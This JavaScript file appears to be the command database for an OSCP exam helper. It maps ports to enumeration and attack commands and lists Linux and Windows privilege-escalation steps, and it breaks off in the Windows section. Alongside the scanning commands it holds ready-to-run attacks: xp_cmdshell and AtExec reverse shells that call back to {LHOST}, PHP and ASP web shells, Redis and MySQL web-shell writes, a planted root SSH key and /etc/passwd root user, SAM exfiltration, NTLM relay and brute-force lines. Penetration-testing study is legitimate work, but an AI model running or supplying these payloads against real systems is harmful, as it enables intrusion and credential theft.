/* ═══════════════════════════════════════════════════════════════
   OSCP Helper — Command Database (Notion-sourced + Enhanced)
   ═══════════════════════════════════════════════════════════════ */

// ── Port → Commands (OS-agnostic, shown on all standalone tabs) ──
const PORT_COMMANDS = {
    21: {
        name: 'FTP',
        commands: [
            { label: 'FTP Login', cmd: 'ftp {IP}' },
            { label: 'Nmap FTP Anon Check', cmd: 'nmap --script ftp-anon -p 21 {IP}' },
            { label: 'NXC FTP Anonymous Enum', cmd: 'nxc ftp "{IP}" -u \'anonymous\' -p \'anonymous\' --enum' },
            { label: 'Hydra FTP Brute', cmd: 'hydra -l {USER} -P /usr/share/wordlists/rockyou.txt ftp://{IP}' },
            { label: 'FTP List All Files', cmd: 'ls -la' },
            { label: 'FTP Recursive Download', cmd: 'prompt off\nrecurse on\nmget *' },
            { label: 'Wget Mirror FTP', cmd: 'wget -r --no-passive ftp://anonymous:anonymous@{IP}/' }
        ]
    },
    22: {
        name: 'SSH',
        commands: [
            { label: 'SSH Login', cmd: 'ssh {USER}@{IP}' },
            { label: 'SSH with Key', cmd: 'ssh -i id_rsa {USER}@{IP}' },
            { label: 'Hydra SSH Brute', cmd: 'hydra -l {USER} -P /usr/share/wordlists/rockyou.txt {IP} ssh' },
            { label: 'SSH Tunnel Local Port', cmd: 'ssh -L 10000:localhost:10000 {USER}@{IP}' },
            { label: 'SSH Dynamic SOCKS Proxy', cmd: 'ssh -D 1080 {USER}@{IP}' },
            { label: 'SSH Remote Port Forward', cmd: 'ssh -R 8080:localhost:80 {USER}@{IP}' }
        ]
    },
    25: {
        name: 'SMTP',
        commands: [
            { label: 'Nmap SMTP Enum', cmd: 'nmap -p 25 --script smtp-enum-users,smtp-commands,smtp-ntlm-info {IP}' },
            { label: 'SMTP User Enum (VRFY)', cmd: 'smtp-user-enum -M VRFY -U /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -t {IP}' },
            { label: 'SMTP User Enum (RCPT)', cmd: 'smtp-user-enum -M RCPT -U /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -t {IP}' },
            { label: 'Telnet SMTP Banner', cmd: 'telnet {IP} 25' },
            { label: 'Swaks Send Email', cmd: 'swaks --to victim@{IP} --from attacker@{IP} --server {IP} --body "Click http://{LHOST}/exploit"' },
            { label: 'Sendmail Client', cmd: 'sendEmail -t victim@{IP} -f attacker@{IP} -s {IP} -u "Subject" -m "Body" -a /path/to/attachment' }
        ]
    },
    53: {
        name: 'DNS',
        commands: [
            { label: 'DNS Zone Transfer', cmd: 'dig axfr @{IP} {DOMAIN}' },
            { label: 'DNS Enum', cmd: 'dnsenum {DOMAIN} --dnsserver {IP}' },
            { label: 'Nslookup Reverse', cmd: 'nslookup {IP} {IP}' },
            { label: 'Gobuster DNS', cmd: 'gobuster dns -d {DOMAIN} -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -r {IP}:53' }
        ]
    },
    80: {
        name: 'HTTP',
        commands: [
            { label: 'WhatWeb Fingerprint', cmd: 'whatweb http://{IP}' },
            { label: 'Nikto Scan', cmd: 'nikto -h http://{IP}' },
            { label: 'Gobuster Dir Scan', cmd: 'gobuster dir -u http://{IP} -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 100 -q' },
            { label: 'Gobuster + Extensions', cmd: 'gobuster dir -u http://{IP} -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,bak,old,asp,aspx -t 60' },
            { label: 'Feroxbuster Deep', cmd: 'feroxbuster -u http://{IP} -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html -t 60' },
            { label: 'Wfuzz Subdomain', cmd: 'wfuzz -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u "http://{IP}" -H "Host: FUZZ.{IP}" --hc 404' },
            { label: 'Curl Headers', cmd: 'curl -I http://{IP}' },
            { label: 'Hydra HTTP POST Form', cmd: 'hydra -l {USER} -P /usr/share/wordlists/rockyou.txt {IP} http-post-form "/index.php:fm_usr=user&fm_pwd=^PASS^:Login failed. Invalid"' },
            { label: 'SQLMap from Request', cmd: 'sqlmap -r request.txt --dbms=mysql --dump' },
            { label: 'SQLMap URL', cmd: 'sqlmap -u "http://{IP}/page.php?id=1" --batch --dump' }
        ]
    },
    110: {
        name: 'POP3',
        commands: [
            { label: 'Nmap POP3 Enum', cmd: 'nmap -p 110 --script pop3-capabilities,pop3-ntlm-info {IP}' },
            { label: 'Telnet POP3', cmd: 'telnet {IP} 110' },
            { label: 'POP3 Login', cmd: 'USER {USER}\nPASS {PASS}' },
            { label: 'POP3 List Emails', cmd: 'LIST' },
            { label: 'POP3 Read Email', cmd: 'RETR 1' },
            { label: 'Hydra POP3 Brute', cmd: 'hydra -l {USER} -P /usr/share/wordlists/rockyou.txt -f {IP} pop3' }
        ]
    },
    111: {
        name: 'RPCbind',
        commands: [
            { label: 'Nmap RPCbind', cmd: 'nmap -p 111 --script rpcinfo {IP}' },
            { label: 'RPCinfo', cmd: 'rpcinfo -p {IP}' }
        ]
    },
    113: {
        name: 'Ident',
        commands: [
            { label: 'Nmap Ident Users', cmd: 'nmap -p 113 --script auth-owners {IP}' },
            { label: 'Ident User Enum', cmd: 'ident-user-enum {IP} 22 80 25 445' }
        ]
    },
    135: {
        name: 'RPC',
        commands: [
            { label: 'NXC RPC Null Enum', cmd: 'nxc rpc "{IP}" -u \'\' -p \'\' --enum' },
            { label: 'RPCclient Null Session', cmd: 'rpcclient -U "" -N {IP}' },
            { label: 'RPCclient Enum Users', cmd: 'rpcclient -U "" -N {IP} -c "enumdomusers"' },
            { label: 'RPCclient Enum Groups', cmd: 'rpcclient -U "" -N {IP} -c "enumdomgroups"' }
        ]
    },
    139: {
        name: 'SMB (NetBIOS)',
        commands: [
            { label: 'NXC SMB Info', cmd: 'nxc smb "{IP}"' },
            { label: 'NXC Null Shares', cmd: 'nxc smb "{IP}" -u \'\' -p \'\' --shares' },
            { label: 'NXC Guest Shares+Users', cmd: 'nxc smb "{IP}" -u \'guest\' -p \'\' --shares --users' },
            { label: 'NXC RID Brute', cmd: 'nxc smb "{IP}" -u \'guest\' -p \'\' --rid-brute' },
            { label: 'NXC Password Policy', cmd: 'nxc smb "{IP}" -u \'\' -p \'\' --pass-pol' },
            { label: 'NXC SAM Dump', cmd: 'nxc smb "{IP}" -u \'\' -p \'\' --sam' },
            { label: 'NXC Spider Plus', cmd: 'nxc smb "{IP}" -u "" -p "" -M spider_plus -o OUTPUT_FOLDER="spider_plus"' },
            { label: 'NXC GPP Password', cmd: 'nxc smb "{IP}" -u "" -p "" -M gpp_password' },
            { label: 'NXC GPP Autologin', cmd: 'nxc smb "{IP}" -u "" -p "" -M gpp_autologin' },
            { label: 'NXC Sessions+Loggedon', cmd: 'nxc smb "{IP}" -u "" -p "" --sessions --loggedon-users' },
            { label: 'NXC Local Auth Shares', cmd: 'nxc smb "{IP}" -u "" -p "" --local-auth --shares' },
            { label: 'Enum4Linux', cmd: 'enum4linux -a {IP}' },
            { label: 'SMBClient List Shares', cmd: 'smbclient -N -L \\\\\\\\{IP}' },
            { label: 'SMBMap', cmd: 'smbmap -H {IP}' },
            { label: 'SMBClient Auth Connect', cmd: 'smbclient -U {USER} \\\\\\\\{IP}\\\\{SHARE}' },
            { label: 'SMB Recursive Download', cmd: 'prompt off\nrecurse on\nmget *' }
        ]
    },
    161: {
        name: 'SNMP',
        commands: [
            { label: 'Onesixtyone Community Brute', cmd: 'onesixtyone -c /usr/share/wordlists/seclists/Discovery/SNMP/snmp.txt {IP}' },
            { label: 'SNMP Bulk Walk', cmd: 'snmpbulkwalk -c public -v2c {IP} .' },
            { label: 'SNMP Walk v1', cmd: 'snmpwalk -c public -v1 {IP}' },
            { label: 'SNMP Walk Users', cmd: 'snmpwalk -c public -v1 {IP} 1.3.6.1.4.1.77.1.2.25' },
            { label: 'SNMP Walk Processes', cmd: 'snmpwalk -c public -v1 {IP} 1.3.6.1.2.1.25.4.2.1.2' },
            { label: 'SNMP Walk TCP Ports', cmd: 'snmpwalk -c public -v1 {IP} 1.3.6.1.2.1.6.13.1.3' },
            { label: 'SNMP Walk Software', cmd: 'snmpwalk -c public -v1 {IP} 1.3.6.1.2.1.25.6.3.1.2' },
            { label: 'SNMP Check', cmd: 'snmp-check {IP} -c public' },
            { label: 'Nmap SNMP Sweep', cmd: 'nmap -sU --open -p 161 {IP} -oG snmp-sweep.txt' }
        ]
    },
    389: {
        name: 'LDAP',
        commands: [
            { label: 'NXC LDAP Null', cmd: 'nxc ldap "{IP}" -u \'\' -p \'\'' },
            { label: 'NXC AS-REP Roast', cmd: 'nxc ldap "{IP}" -u "" -p "" --asreproast' },
            { label: 'NXC Kerberoasting', cmd: 'nxc ldap "{IP}" -u "" -p "" --kerberoasting' },
            { label: 'NXC BloodHound Collect', cmd: 'nxc ldap "{IP}" -u "" -p "" --bloodhound -c All' },
            { label: 'NXC Admin Count', cmd: 'nxc ldap "{IP}" -u "" -p "" --admin-count' },
            { label: 'NXC MAQ Check', cmd: 'nxc ldap "{IP}" -u "" -p "" -M maq' },
            { label: 'NXC LAPS', cmd: 'nxc ldap "{IP}" -u "" -p "" -M laps' },
            { label: 'NXC Get Desc Users', cmd: 'nxc ldap "{IP}" -u "" -p "" -M get-desc-users' },
            { label: 'NXC Trusted Delegation', cmd: 'nxc ldap "{IP}" -u "" -p "" --trusted-for-delegation' },
            { label: 'NXC DACL Read', cmd: 'nxc ldap "{IP}" -u "" -p "" -M daclread' },
            { label: 'LDAPsearch Anon', cmd: 'ldapsearch -x -H ldap://{IP} -b "dc=domain,dc=local"' },
            { label: 'LDAPsearch Namingcontexts', cmd: 'ldapsearch -x -H ldap://{IP} -s base namingcontexts' }
        ]
    },
    443: {
        name: 'HTTPS',
        commands: [
            { label: 'WhatWeb HTTPS', cmd: 'whatweb https://{IP}' },
            { label: 'Nikto HTTPS', cmd: 'nikto -h https://{IP}' },
            { label: 'Gobuster Dir HTTPS', cmd: 'gobuster dir -u https://{IP} -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 100 -q -k' },
            { label: 'Feroxbuster HTTPS', cmd: 'feroxbuster -u https://{IP} -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html -t 60 -k' },
            { label: 'SSLScan', cmd: 'sslscan {IP}' },
            { label: 'Nmap SSL Cert', cmd: 'nmap -p 443 --script ssl-cert {IP}' },
            { label: 'Curl HTTPS Headers', cmd: 'curl -Ik https://{IP}' }
        ]
    },
    445: {
        name: 'SMB',
        commands: [
            { label: 'NXC SMB Info', cmd: 'nxc smb "{IP}"' },
            { label: 'NXC Null Shares', cmd: 'nxc smb "{IP}" -u \'\' -p \'\' --shares' },
            { label: 'NXC Guest Shares+Users', cmd: 'nxc smb "{IP}" -u \'guest\' -p \'\' --shares --users' },
            { label: 'NXC RID Brute', cmd: 'nxc smb "{IP}" -u \'guest\' -p \'\' --rid-brute' },
            { label: 'NXC Password Policy', cmd: 'nxc smb "{IP}" -u \'\' -p \'\' --pass-pol' },
            { label: 'NXC SAM Dump', cmd: 'nxc smb "{IP}" -u \'\' -p \'\' --sam' },
            { label: 'Enum4Linux', cmd: 'enum4linux -a {IP}' },
            { label: 'SMBClient List Shares', cmd: 'smbclient -N -L \\\\\\\\{IP}' },
            { label: 'SMBMap', cmd: 'smbmap -H {IP}' }
        ]
    },
    1433: {
        name: 'MSSQL',
        commands: [
            { label: 'Impacket MSSQL Client', cmd: 'impacket-mssqlclient {USER}@{IP} -windows-auth' },
            { label: 'Enable xp_cmdshell', cmd: "EXECUTE sp_configure 'show advanced options', 1; RECONFIGURE;\nEXECUTE sp_configure 'xp_cmdshell', 1; RECONFIGURE;" },
            { label: 'EXECUTE whoami', cmd: "EXECUTE xp_cmdshell 'whoami';" },
            { label: 'xp_cmdshell Download nc', cmd: 'xp_cmdshell "powershell.exe wget http://{LHOST}/nc.exe -OutFile c:\\\\Users\\Public\\\\nc.exe"' },
            { label: 'xp_cmdshell Reverse Shell', cmd: 'xp_cmdshell "c:\\\\Users\\Public\\\\nc.exe -e cmd.exe {LHOST} {LPORT}"' },
            { label: 'MSSQL Capture NTLM Hash', cmd: "EXEC master..xp_dirtree '\\\\\\\\{LHOST}\\\\share'" },
            { label: 'MSSQL Read File', cmd: "SELECT * FROM OPENROWSET(BULK 'C:\\\\Windows\\\\system.ini', SINGLE_CLOB) AS x;" },
            { label: 'Hydra MSSQL Brute', cmd: 'hydra -l sa -P /usr/share/wordlists/rockyou.txt {IP} mssql' },
            { label: 'NXC MSSQL Auth', cmd: 'nxc mssql "{IP}" -u {USER} -p {PASS}' }
        ]
    },
    2049: {
        name: 'NFS',
        commands: [
            { label: 'NXC NFS Enum', cmd: 'nxc nfs "{IP}"' },
            { label: 'Show NFS Exports', cmd: 'showmount -e {IP}' },
            { label: 'Mount NFS Share', cmd: 'sudo mount -t nfs {IP}:/share /mnt/nfs' },
            { label: 'Mount NFS No-Root-Squash', cmd: 'sudo mount -o vers=3 {IP}:/share /mnt/nfs' }
        ]
    },
    3306: {
        name: 'MySQL',
        commands: [
            { label: 'MySQL Login', cmd: 'mysql -h {IP} -u {USER} -p' },
            { label: 'MySQL Login Root No Pass', cmd: 'mysql -h {IP} -u root' },
            { label: 'Show Databases', cmd: 'SHOW DATABASES;' },
            { label: 'Show Tables', cmd: 'USE database_name; SHOW TABLES;' },
            { label: 'Dump Users', cmd: 'SELECT user, authentication_string FROM mysql.user;' },
            { label: 'MySQL Read File', cmd: "SELECT LOAD_FILE('/etc/passwd');" },
            { label: 'MySQL Write File', cmd: "SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php';" },
            { label: 'Hydra MySQL Brute', cmd: 'hydra -l root -P /usr/share/wordlists/rockyou.txt {IP} mysql' },
            { label: 'Nmap MySQL Enum', cmd: 'nmap -p 3306 --script mysql-enum,mysql-info,mysql-databases {IP}' }
        ]
    },
    3389: {
        name: 'RDP',
        commands: [
            { label: 'xfreerdp Connect', cmd: 'xfreerdp /u:{USER} /p:{PASS} /v:{IP} /dynamic-resolution /auto-reconnect /drive:tools,/home/kali/Documents/OSCP/Tools/Windows/ /clipboard' },
            { label: 'xfreerdp Hash (PtH)', cmd: 'xfreerdp /u:{USER} /pth:{HASH} /v:{IP} /dynamic-resolution /auto-reconnect /clipboard' },
            { label: 'Nmap RDP Scripts', cmd: 'nmap -p 3389 --script rdp-ntlm-info {IP}' },
            { label: 'Hydra RDP Brute', cmd: 'hydra -l {USER} -P /usr/share/wordlists/rockyou.txt {IP} rdp' }
        ]
    },
    5432: {
        name: 'PostgreSQL',
        commands: [
            { label: 'PSQL Login', cmd: 'psql -h {IP} -U {USER} -d postgres' },
            { label: 'List Databases', cmd: '\\list' },
            { label: 'List Tables', cmd: '\\dt' },
            { label: 'Read File (Superuser)', cmd: "SELECT pg_read_file('/etc/passwd');" },
            { label: 'Command Exec', cmd: "COPY (SELECT '') TO PROGRAM 'id';" },
            { label: 'Hydra PostgreSQL Brute', cmd: 'hydra -l postgres -P /usr/share/wordlists/rockyou.txt {IP} postgres' }
        ]
    },
    5985: {
        name: 'WinRM',
        commands: [
            { label: 'Evil-WinRM Login', cmd: 'evil-winrm -i {IP} -u {USER} -p {PASS}' },
            { label: 'Evil-WinRM Hash', cmd: 'evil-winrm -i {IP} -u {USER} -H {HASH}' },
            { label: 'NXC WinRM Check', cmd: 'nxc winrm "{IP}" -u {USER} -p {PASS}' }
        ]
    },
    6379: {
        name: 'Redis',
        commands: [
            { label: 'Redis CLI Connect', cmd: 'redis-cli -h {IP}' },
            { label: 'Redis INFO', cmd: 'redis-cli -h {IP} INFO' },
            { label: 'Redis KEYS', cmd: 'redis-cli -h {IP} KEYS *' },
            { label: 'Redis GET Key', cmd: 'redis-cli -h {IP} GET key_name' },
            { label: 'Redis Webshell Write', cmd: 'redis-cli -h {IP}\nCONFIG SET dir /var/www/html/\nCONFIG SET dbfilename shell.php\nSET payload "<?php system($_GET[\'cmd\']); ?>"\nSAVE' },
            { label: 'Redis SSH Key Write', cmd: 'redis-cli -h {IP}\nCONFIG SET dir /root/.ssh/\nCONFIG SET dbfilename authorized_keys\nSET payload "\\n\\nssh-rsa AAAA...your_key...\\n\\n"\nSAVE' },
            { label: 'Redis RCE Tool', cmd: 'python3 redis-rce.py -r {IP} -L {LHOST} -P {LPORT} -f module.so' }
        ]
    },
    8080: {
        name: 'HTTP Alt',
        commands: [
            { label: 'WhatWeb', cmd: 'whatweb http://{IP}:8080' },
            { label: 'Gobuster Dir Scan', cmd: 'gobuster dir -u http://{IP}:8080 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 100 -q' },
            { label: 'Feroxbuster', cmd: 'feroxbuster -u http://{IP}:8080 -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html -t 60' },
            { label: 'Nikto', cmd: 'nikto -h http://{IP}:8080' }
        ]
    },
    8443: {
        name: 'HTTPS Alt',
        commands: [
            { label: 'WhatWeb HTTPS', cmd: 'whatweb https://{IP}:8443' },
            { label: 'Gobuster HTTPS', cmd: 'gobuster dir -u https://{IP}:8443 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 100 -q -k' },
            { label: 'SSLScan', cmd: 'sslscan {IP}:8443' }
        ]
    }
};

// ── OS-Agnostic Utility Commands (always shown) ──
const COMMANDS_AGNOSTIC = [
    {
        category: '🔍 Nmap',
        commands: [
            { label: 'Full TCP Scan', cmd: 'nmap -Pn -sC -sV --max-retries 2 -p- {IP}' },
            { label: 'Quick TCP Scan', cmd: 'nmap -sC -sV -Pn -p 21,22,25,53,80,110,135,139,443,445,1433,3306,3389,5432,5985,6379,8080,8443 -vvv --max-retries 2 {IP}' },
            { label: 'UDP Top 200', cmd: 'sudo nmap -sU --top-ports 200 --max-retries 1 {IP}' },
            { label: 'Rustscan', cmd: 'rustscan -a {IP} -- -sC -sV -vvv' },
            { label: 'Nmap Vuln Scan', cmd: 'nmap -Pn --script vuln -p- {IP}' }
        ]
    },
    {
        category: '📁 Download / Upload',
        commands: [
            { label: 'Certutil Download', cmd: 'certutil -urlcache -f http://{LHOST}/file.exe outfile.exe' },
            { label: 'Wget Download', cmd: 'wget http://{LHOST}/file -O outfile' },
            { label: 'Curl Download', cmd: 'curl http://{LHOST}/file -o outfile' },
            { label: 'PowerShell Download', cmd: 'powershell -c "(New-Object Net.WebClient).DownloadFile(\'http://{LHOST}/file.exe\',\'C:\\\\Users\\\\Public\\\\file.exe\')"' },
            { label: 'Python HTTP Server', cmd: 'python3 -m http.server 8000' },
            { label: 'Python Upload Server', cmd: 'python3 -m uploadserver 6942' },
            { label: 'Curl Upload', cmd: 'curl.exe -X POST http://{LHOST}:6942/upload -F "files=@SAM"' },
            { label: 'Impacket SMB Server', cmd: 'impacket-smbserver share . -smb2support' },
            { label: 'Copy to SMB Share', cmd: 'copy filename \\\\{LHOST}\\share\\' }
        ]
    },
    {
        category: '🔓 John the Ripper',
        commands: [
            { label: 'John Wordlist', cmd: 'john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt' },
            { label: 'John NT Format', cmd: 'john --format=nt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt' },
            { label: 'John Show', cmd: 'john --show hash.txt' },
            { label: 'John Custom Rules', cmd: 'john --wordlist=/usr/share/wordlists/rockyou.txt --rules=best64 hash.txt' },
            { label: 'zip2john', cmd: 'zip2john file.zip > hash.txt' },
            { label: 'rar2john', cmd: 'rar2john file.rar > hash.txt' },
            { label: 'ssh2john', cmd: 'ssh2john id_rsa > hash.txt' },
            { label: 'keepass2john', cmd: 'keepass2john Database.kdbx > hash.txt' },
            { label: 'gpg2john', cmd: 'gpg2john key.gpg > hash.txt' }
        ]
    },
    {
        category: '🔓 Hashcat',
        commands: [
            { label: 'NTLM Crack', cmd: 'hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force' },
            { label: 'NetNTLMv2 Crack', cmd: 'hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force' },
            { label: 'KeePass Crack', cmd: 'hashcat -m 13400 hash.txt /usr/share/wordlists/rockyou.txt' },
            { label: 'Kerberoast (TGS)', cmd: 'hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt --force' },
            { label: 'AS-REP Roast', cmd: 'hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt --force' },
            { label: 'MD5 Crack', cmd: 'hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt --force' },
            { label: 'SHA256 Crack', cmd: 'hashcat -m 1400 hash.txt /usr/share/wordlists/rockyou.txt --force' }
        ]
    },
    {
        category: '🔀 Ligolo-ng',
        commands: [
            { label: 'Setup TUN Interface', cmd: 'sudo ip tuntap add user kali mode tun ligolo\nsudo ip link set ligolo up' },
            { label: 'Start Proxy', cmd: './proxy -api-laddr 127.0.0.1:8081 -selfcert' },
            { label: 'Agent (Windows)', cmd: 'Start-Process -FilePath ".\\\\agent.exe" -ArgumentList "-connect {LHOST}:11601 -retry -ignore-cert" -WindowStyle Hidden' },
            { label: 'Agent (Linux)', cmd: './agent -connect {LHOST}:11601 -retry -ignore-cert' },
            { label: 'Add Route', cmd: 'sudo ip route add 10.10.1.0/24 dev ligolo' },
            { label: 'Add Listener', cmd: 'listener_add --addr 0.0.0.0:8081 --to 127.0.0.1:6942' }
        ]
    },
    {
        category: '📝 Exiftool',
        commands: [
            { label: 'Extract Metadata', cmd: 'exiftool -a -u file.pdf' }
        ]
    },
    {
        category: '🏁 Flag Commands',
        commands: [
            { label: 'Linux Flag Proof', cmd: 'pwd && ifconfig && hostname && whoami && cat proof.txt' },
            { label: 'Windows Flag Proof', cmd: 'dir && ipconfig && hostname && whoami && type proof.txt' },
            { label: 'Linux Local Flag', cmd: 'cat local.txt' },
            { label: 'Windows Local Flag', cmd: 'type local.txt' }
        ]
    },
    {
        category: '🔗 Impacket Exec\'s',
        commands: [
            { label: 'WMI Exec (Password)', cmd: 'impacket-wmiexec {DOMAIN}/{USER}:\'{PASS}\'@{IP}' },
            { label: 'WMI Exec (Hash)', cmd: 'impacket-wmiexec -hashes :{HASH} {DOMAIN}/{USER}@{IP}' },
            { label: 'PSExec (Password)', cmd: 'impacket-psexec {DOMAIN}/{USER}:\'{PASS}\'@{IP}' },
            { label: 'PSExec (Hash)', cmd: 'impacket-psexec -hashes :{HASH} {DOMAIN}/{USER}@{IP}' },
            { label: 'AtExec (Password)', cmd: 'impacket-atexec {DOMAIN}/{USER}:\'{PASS}\'@{IP} \'whoami\'' },
            { label: 'AtExec Reverse Shell', cmd: 'impacket-atexec -hashes :{HASH} {DOMAIN}/{USER}@{IP} \'C:\\\\Users\\\\Public\\\\nc.exe -e cmd.exe {LHOST} {LPORT}\'' },
            { label: 'SMBExec (Password)', cmd: 'impacket-smbexec {DOMAIN}/{USER}:\'{PASS}\'@{IP}' },
            { label: 'DcomExec (Password)', cmd: 'impacket-dcomexec {DOMAIN}/{USER}:\'{PASS}\'@{IP}' }
        ]
    },
    {
        category: '🔐 Responder / NTLM Relay',
        commands: [
            { label: 'Start Responder', cmd: 'sudo responder -I tun0' },
            { label: 'NTLM Relay', cmd: 'impacket-ntlmrelayx --no-http-server -smb2support -t {IP} -c "powershell -enc <BASE64>"' }
        ]
    },
    {
        category: '🌐 Web Shells',
        commands: [
            { label: 'PHP Simple Backdoor', cmd: '<?php echo system($_GET[\'cmd\']);?>' },
            { label: 'PHP Full Webshell', cmd: '<?php\nif(isset($_REQUEST[\'cmd\'])){\n    echo "<pre>";\n    $cmd = ($_REQUEST[\'cmd\']);\n    system($cmd);\n    echo "</pre>";\n    die;\n}\n?>' },
            { label: 'ASP Webshell', cmd: '<%response.write CreateObject("WScript.Shell").Exec(Request("cmd")).StdOut.ReadAll()%>' }
        ]
    },
    {
        category: '🛡️ SecretsDump',
        commands: [
            { label: 'Local SAM Dump', cmd: 'sudo impacket-secretsdump -sam SAM -system SYSTEM LOCAL' },
            { label: 'Remote SecretsDump', cmd: 'impacket-secretsdump {DOMAIN}/{USER}:\'{PASS}\'@{IP}' },
            { label: 'SecretsDump Hash', cmd: 'impacket-secretsdump -hashes :{HASH} {DOMAIN}/{USER}@{IP}' }
        ]
    },
    {
        category: '📦 VPN Fix',
        commands: [
            { label: 'Set MTU', cmd: 'sudo ip link set dev tun0 mtu 1350' }
        ]
    }
];

// ── Linux-Only Privesc Commands ──
const COMMANDS_LINUX = [
    {
        category: '🐚 Shell Upgrade',
        commands: [
            { label: 'Bash Script Spawn', cmd: 'SHELL=/bin/bash script -q /dev/null' },
            { label: 'Python PTY Spawn', cmd: "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'" },
            { label: 'Full TTY Upgrade', cmd: "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'\n# Ctrl+Z\nstty raw -echo; fg\nexport TERM=xterm\nexport SHELL=/bin/bash" }
        ]
    },
    {
        category: '⬆️ Privilege Escalation Checks',
        commands: [
            { label: 'Sudo Permissions', cmd: 'sudo -l' },
            { label: 'SUID Binaries', cmd: 'find / -perm -u=s -type f 2>/dev/null' },
            { label: 'SGID Binaries', cmd: 'find / -perm -g=s -type f 2>/dev/null' },
            { label: 'Capabilities', cmd: '/usr/sbin/getcap -r / 2>/dev/null' },
            { label: 'Writable Directories', cmd: 'find / -writable -type d 2>/dev/null' },
            { label: 'World Writable Files', cmd: 'find / -writable -type f 2>/dev/null | grep -v proc' },
            { label: 'LinPEAS', cmd: 'curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh' },
            { label: 'Linux Exploit Suggestor', cmd: './linux-exploit-suggester.sh' }
        ]
    },
    {
        category: '⏰ Cron Jobs',
        commands: [
            { label: 'View Crontab', cmd: 'cat /etc/crontab' },
            { label: 'List Cron Dirs', cmd: 'ls -la /etc/cron.*/' },
            { label: 'Grep Cron Logs', cmd: 'grep "CRON" /var/log/syslog' },
            { label: 'User Crontabs', cmd: 'ls -la /var/spool/cron/crontabs/' },
            { label: 'Pspy (Monitor Processes)', cmd: './pspy64' }
        ]
    },
    {
        category: '📋 System Info',
        commands: [
            { label: 'OS Release', cmd: 'cat /etc/os-release' },
            { label: 'Kernel Version', cmd: 'uname -a' },
            { label: 'Architecture', cmd: 'arch' },
            { label: 'Running Services', cmd: 'ss -tulpn' },
            { label: 'Running Processes', cmd: 'ps aux' },
            { label: 'Internal Network', cmd: 'ip a; ip route' },
            { label: 'Mounted Disks', cmd: 'lsblk' },
            { label: 'Fstab Mounts', cmd: 'cat /etc/fstab' },
            { label: 'Hidden Files', cmd: 'ls -la' },
            { label: 'Loaded Modules', cmd: 'lsmod' },
            { label: 'Users with Shell', cmd: 'cat /etc/passwd | grep -v nologin | grep -v false' }
        ]
    },
    {
        category: '🔍 Credential Hunting',
        commands: [
            { label: 'Grep Passwords Recursively', cmd: 'grep -r -i -E "password|passwd|pwd|secret|token|credentials" / 2>/dev/null' },
            { label: 'Watch for Passwords', cmd: 'watch -n 1 "ps -aux | grep pass"' },
            { label: 'Tcpdump Passwords', cmd: 'sudo tcpdump -i lo -A | grep "pass"' },
            { label: 'Bash History', cmd: 'cat ~/.bash_history' },
            { label: 'All Users History', cmd: 'cat /home/*/.bash_history 2>/dev/null' },
            { label: 'SSH Keys', cmd: 'find / -name "id_rsa" -o -name "id_ed25519" 2>/dev/null' },
            { label: 'Config Files', cmd: 'find / -name "*.conf" -o -name "*.config" -o -name "*.ini" -o -name "*.env" 2>/dev/null | head -30' },
            { label: 'Database Files', cmd: 'find / -name "*.db" -o -name "*.sqlite" -o -name "*.sqlite3" 2>/dev/null' },
            { label: 'Mimipenguin', cmd: 'sudo python3 mimipenguin.py' },
            { label: 'LaZagne', cmd: 'sudo python2.7 laZagne.py all' }
        ]
    },
    {
        category: '🔧 Binary / PATH Exploit',
        commands: [
            { label: 'Hijack PATH', cmd: 'export PATH=/tmp:$PATH' },
            { label: 'Create Fake Binary', cmd: 'echo "/bin/bash" > /tmp/target_binary\nchmod +x /tmp/target_binary' }
        ]
    },
    {
        category: '🧮 Kernel Exploit',
        commands: [
            { label: 'Searchsploit Kernel', cmd: 'searchsploit "linux kernel Ubuntu 16 Local Privilege Escalation" | grep "4."' },
            { label: 'Kernel Module Info', cmd: '/sbin/modinfo libata' }
        ]
    },
    {
        category: '👤 Add Root User',
        commands: [
            { label: 'Generate Password Hash', cmd: 'openssl passwd w00t' },
            { label: 'Append to /etc/passwd', cmd: 'echo "root2:Fdzt.eqJQ4s0g:0:0:root:/root:/bin/bash" >> /etc/passwd' }
        ]
    },
    {
        category: '🗂️ Disk Group Exploit',
        commands: [
            { label: 'Debugfs Mount', cmd: 'debugfs /dev/mapper/ubuntu--vg-ubuntu--lv' }
        ]
    },
    {
        category: '🔥 Wildcard Exploit',
        commands: [
            { label: 'Tar Wildcard Exploit', cmd: 'echo "" > "--checkpoint-action=exec=sh shell.sh"\necho "" > --checkpoint=1' }
        ]
    }
];

// ── Windows-Only Privesc Commands ──
const COMMANDS_WINDOWS = [
    {
        category: '📋 System Info',
        commands: [
            { label: 'Systeminfo', cmd: 'systeminfo' },
            { label: 'IP Config', cmd: 'ipconfig /all' },
            { label: 'ARP Table', cmd: 'arp -a' },
            { label: 'Routing Table', cmd: 'route print' },
            { label: 'Patch Level', cmd: 'wmic qfe list brief' },
            { label: 'Hotfix List', cmd: 'Get-HotFix | ft -AutoSize' },
            { label: 'Defender Status', cmd: 'Get-MpComputerStatus' },
